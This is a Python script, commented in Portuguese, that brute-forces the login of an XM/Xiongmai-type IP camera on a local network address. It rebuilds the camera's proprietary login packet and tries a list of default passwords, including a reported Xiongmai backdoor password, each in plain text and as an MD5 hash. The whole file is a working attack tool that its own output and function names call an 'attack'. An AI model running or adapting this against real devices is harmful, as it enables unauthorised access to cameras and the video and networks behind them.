import os
import socket
import struct
import json
import hashlib
import time

# --- CONFIGURAÇÕES ---
IP_CAMERA = "192.168.0.101"
PORTA = 34567
USUARIO = os.getenv("CAM_USER", "<REDACTED_CAMERA_USER>") # Tente 'default' ou 'user' se admin falhar depois

# Lista de senhas comuns para câmeras XM/Sofia/Generic
LISTA_SENHAS = [
    "",             # Vazia
    "123456",       # Padrão muito comum
    "admin",    "12345",
    "888888",       # Padrão VStarCam/Outras
    "666666",
    "123456789",
    "tlJwpbo6",     # Backdoor conhecida da Xiongmai
    "xmhdipc",      # Padrão XM
    "default",
    "111111",
    "000000",
    "54321",
    "12345678"
]

def criar_pacote(senha_teste):
    # Tenta enviar a senha. O protocolo XM às vezes exige MD5 duplo ou simples.
    # Vamos testar enviar o que recebermos (seja texto ou hash)
    
    login_payload = {
        "EncryptType": "MD5",
        "LoginType": "TreeView",
        "PassWord": senha_teste,
        "UserName": USUARIO,
        "Name": "Login",
        "SessionID": "0x00000000"
    }
    json_str = json.dumps(login_payload).replace(" ", "")
    payload_bytes = json_str.encode('utf-8')
    
    # Cabeçalho reconstruído (Baseado na sua captura anterior)
    head = b'\xff\x00\x00\x00'
    session = b'\x00\x00\x00\x00'
    sequence = b'\x00\x00\x00\x00'
    msg_id = b'\x00\x00\xe8\x03' # ID 1000
    length = struct.pack('<I', len(payload_bytes))
    
    header = head + session + sequence + msg_id + length
    return header + payload_bytes

def testar_senha(senha_real, senha_envio, tipo):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2) # Timeout curto para ser rápido
        s.connect((IP_CAMERA, PORTA))
        
        pacote = criar_pacote(senha_envio)
        s.send(pacote)
        data = s.recv(2048)
        s.close()
        
        if data:
            resp = data[20:].decode('utf-8', errors='ignore')
            if '"Ret":100' in resp:
                return True
    except:
        pass
    return False

def ataque():
    print(f"[*] Iniciando ataque contra {IP_CAMERA}...")
    print(f"[*] Usuário alvo: {USUARIO}")
    print("-" * 40)

    for senha in LISTA_SENHAS:
        # 1. Testar Senha em Texto Puro
        print(f"Testando '{senha}' (Texto)... ", end='', flush=True)
        if testar_senha(senha, senha, "Texto"):
            print("\n" + "="*40)
            print(f"[!!!] SENHA ENCONTRADA: '{senha}'")
            print("="*40)
            return
        print("X")
        
        # 2. Testar Senha em MD5 (Muitas câmeras só aceitam o hash)
        if senha != "":
            # Hash MD5 simples
            hash_md5 = hashlib.md5(senha.encode()).hexdigest().upper()
            print(f"Testando '{senha}' (MD5: {hash_md5})... ", end='', flush=True)
            if testar_senha(senha, hash_md5, "MD5"):
                print("\n" + "="*40)
                print(f"[!!!] SENHA ENCONTRADA (Via Hash): '{senha}'")
                print("="*40)
                return
            print("X")
            
    print("-" * 40)
    print("[-] Nenhuma senha da lista funcionou.")

if __name__ == "__main__":
    ataque()
